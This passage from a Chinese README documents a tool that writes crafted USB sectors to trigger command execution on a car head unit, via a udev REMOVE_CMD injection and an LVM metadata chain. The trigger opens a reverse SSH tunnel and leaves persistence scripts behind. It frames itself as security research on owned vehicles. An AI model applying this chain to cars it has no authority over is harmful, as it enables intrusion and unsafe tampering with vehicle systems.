**4K 逻辑扇区盘已处理（双平台）。** Windows 版 `UsbDisk.Write()` 先查 `IOCTL_DISK_GET_DRIVE_GEOMETRY_EX` 拿真实逻辑扇区大小；macOS 版 `usbdisk.disk_info()` 从 `diskutil info -plist` 取 `DeviceBlockSize`。两者都「读整块 → 改尾部 512 字节 → 写整块」，4Kn 盘也能写。Windows 写入用 `FILE_FLAG_WRITE_THROUGH`，两平台校验时都**关闭句柄重新打开再读**，绕开写缓存。失败信息带 Win32 错误码的中文说明（写保护 / 4Kn 参数错误 / 设备被占用 / 容量虚标）或首个不一致字节位置，不再统一报成「回读校验失败」。

**macOS 提权写盘走 AppleScript，引号必须用双引号。** `main.swift` 里 `do shell script <script> with administrator privileges` 的脚本串要用 `Backend.osaq()`（AppleScript 双引号字面量，转义 `\` 与 `"`），不能用 `Backend.q()`（shell 单引号）。后者在 AppleScript 里不是字符串定界符，会报 `syntax error: ... 却找到未知的记号 (-2741)`，界面上就显示成「❌ 制作失败」。

**多网卡时建议精确指定 IP。** 自动探测会把 VPN / Parallels / 各类虚拟网卡的私有 IP 都写进触发命令，车机会逐个 `curl`（每个 3 秒超时）。用 `--ips`（mac）或直接在 ①页选网卡（Windows）只写「车机同网段那台 PC 的 IP」，既快又稳。

---

## 常见问题

**Q：状态一直显示「车机隧道 2200：未连接」？**
检查电脑和车机是否在同一可互通的 Wi-Fi；车机侧 `cat /home/tesla/revwatch.log` 看它试了哪些 IP；确认防火墙放行了 8000 / 2222。

**Q：换了 Wi-Fi 之后就不通了？**
需要重新制作 U 盘 —— 触发命令里写死了当时的 PC IP。落地过一次后也可以用「只启动 SSH 通道」+ 车机侧手动 `sh /home/tesla/fixip.sh`（新 IP 会被 `netinfo` 重新填进 `fixip.sh`）。

**Q：U 盘里的文件会不会被清空？**
200.x 的 `REMOVE_CMD` 链不会 —— 只写末尾 N-2 那一个 512 字节扇区，「恢复 U 盘原扇区」可以还原（会先备份到 `.bak`）。
**300.12 的 LVM 链会** —— 整盘写 128 MiB 镜像（读不出文件系统，需要重新格式化才能当普通 U 盘用）；所以它是单独一个按钮、写前弹确认，请用专用盘。

**Q：300.12 车机该点哪个按钮？**
①页 2b 区「制作 300.12 LVM 触发盘（整盘写）」。200.11 及以下还是「一键制作 U 盘并启动 SSH」。不确定固件版本就两个都试（互不干扰：LVM 盘整盘写，REMOVE_CMD 盘只动末扇区）。

**Q：②页的配置读出来是空的？**
隧道未连通时回落到内置 `catalog.tsv`（320 项，只有默认值没有当前值）。连通后走 `car_config.py --dump` 读车机真实值。

**Q：AI 页会不会把我的车机数据传出去？**
不会。API 地址 / Key / 模型只保存在本机，不打包进程序。发给模型的是候选键名与说明，写入始终由本地 `sdv` 执行并回读校验。

---

## 免责声明

本项目仅供**你自己拥有或获授权**车辆的安全研究与自用调试。

- 物理前提：能接触到车机 USB 口
- 适用前提：200.x 及以下固件支持 udev `REMOVE_CMD` 触发链（且 `libblkid` 会把 `E:xxx` 导出成环境变量）；2026.26.300.12 走 LVM PV 元数据触发链（`lvm_usb.py` / 2b 区按钮）；两条链都需实测
- 改动车机配置有风险，可能导致功能异常或 OTA 失败。**请先记下原始值，改完确认再离开**；程序在写入前会自动备份
- 研究结束请清理：车机上的 `/home/tesla/fixip.sh`、`revwatch.sh`、`.ssh/sshd_tesla.conf` 及开机自启；电脑上点「停止后台服务」或 `./run.sh stop`

因使用本项目产生的一切后果由使用者自行承担。
